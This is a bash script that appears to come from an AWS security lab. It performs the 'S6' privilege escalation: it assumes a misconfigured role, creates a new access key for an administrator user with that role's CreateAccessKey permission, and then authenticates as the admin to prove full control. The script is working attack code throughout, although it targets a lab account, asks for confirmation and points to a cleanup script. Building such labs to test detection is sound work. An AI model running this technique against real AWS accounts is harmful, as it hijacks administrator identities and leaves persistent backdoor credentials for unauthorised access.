#!/usr/bin/env bash
# S6 attack: a role creates a NEW ACCESS KEY for an administrator user it does not otherwise
# control, then authenticates as that user with the new key. See scenarios/GROUND_TRUTH.md.
#
# Unlike S1/S3/S4 (which use short-lived assumed-role sessions throughout), this attack's PAYOFF
# is itself a long-lived credential: a static access key for lab-s6-admin. The script never prints
# the key's value, switches to it only in-process, and tells you how to delete it immediately
# afterward. Treat any run of this script as creating a real secret that must be cleaned up.
#
# Set AUTO_YES=1 to skip the confirmation prompt (used by attacks/run_remaining.sh).
set -euo pipefail

region=${AWS_REGION:-us-east-1}
account_id=$(aws sts get-caller-identity --query Account --output text)
start_arn="arn:aws:iam::${account_id}:role/lab-s6-start"
target_user="lab-s6-admin"

echo "Account:      $account_id"
echo "Target role:  $start_arn"
echo "Target user:  $target_user"
echo

if [ "${AUTO_YES:-}" != "1" ]; then
  read -r -p "This will create a NEW ACCESS KEY for lab-s6-admin in YOUR lab account. Continue? [y/N] " ans
  [[ "$ans" == "y" || "$ans" == "Y" ]] || { echo "aborted"; exit 1; }
fi

echo "== Step 0 (as lab-operator, before assuming anything): confirm lab-s6-admin has no keys yet =="
existing=$(aws iam list-access-keys --user-name "$target_user" --query 'AccessKeyMetadata[].AccessKeyId' --output text)
if [ -n "$existing" ]; then
  echo "WARNING: $target_user already has access key(s): $existing. Investigate before continuing."
else
  echo "ok: no existing access keys, as expected"
fi

echo "== Step 1: assume lab-s6-start =="
creds=$(aws sts assume-role --role-arn "$start_arn" --role-session-name s6-attack \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
read -r ak sk st <<<"$creds"
export AWS_ACCESS_KEY_ID=$ak AWS_SECRET_ACCESS_KEY=$sk AWS_SESSION_TOKEN=$st
echo "ok: assumed $start_arn"

echo "== Step 2: before escalation, prove lab-s6-start cannot list users itself =="
if aws iam list-users --region "$region" >/dev/null 2>&1; then
  echo "WARNING: lab-s6-start can already list users before the attack. Investigate before continuing."
else
  echo "ok: denied, as expected"
fi

echo "== Step 3: create a new access key for lab-s6-admin, using lab-s6-start's (vulnerable) permission =="
newkey=$(aws iam create-access-key --user-name "$target_user" \
  --query 'AccessKey.[AccessKeyId,SecretAccessKey]' --output text)
read -r nak nsk <<<"$newkey"
echo "ok: new access key created for $target_user (value not printed)"

# Switch from the temporary assumed-role session to the new, static user key.
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
export AWS_ACCESS_KEY_ID=$nak AWS_SECRET_ACCESS_KEY=$nsk

echo "== Step 4: prove full escalation: list IAM users AS lab-s6-admin =="
# Newly created access keys are also eventually consistent.
ok=0
for i in 1 2 3 4 5 6; do
  if aws iam list-users --region "$region" --query 'Users[].UserName' --output text 2>/tmp/s6_err; then
    ok=1
    break
  fi
  echo "  not yet (attempt $i/6): $(tail -1 /tmp/s6_err)"
  sleep 10
done
rm -f /tmp/s6_err
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY

if [ "$ok" = 1 ]; then
  echo "ESCALATION CONFIRMED: lab-s6-start could create a key for lab-s6-admin and use it as admin."
else
  echo "STILL DENIED after ~60s."
fi

echo
echo "== Done. A real access key now exists for lab-s6-admin. Delete it by running: =="
echo "  attacks/revert_delete_access_keys.sh $target_user"
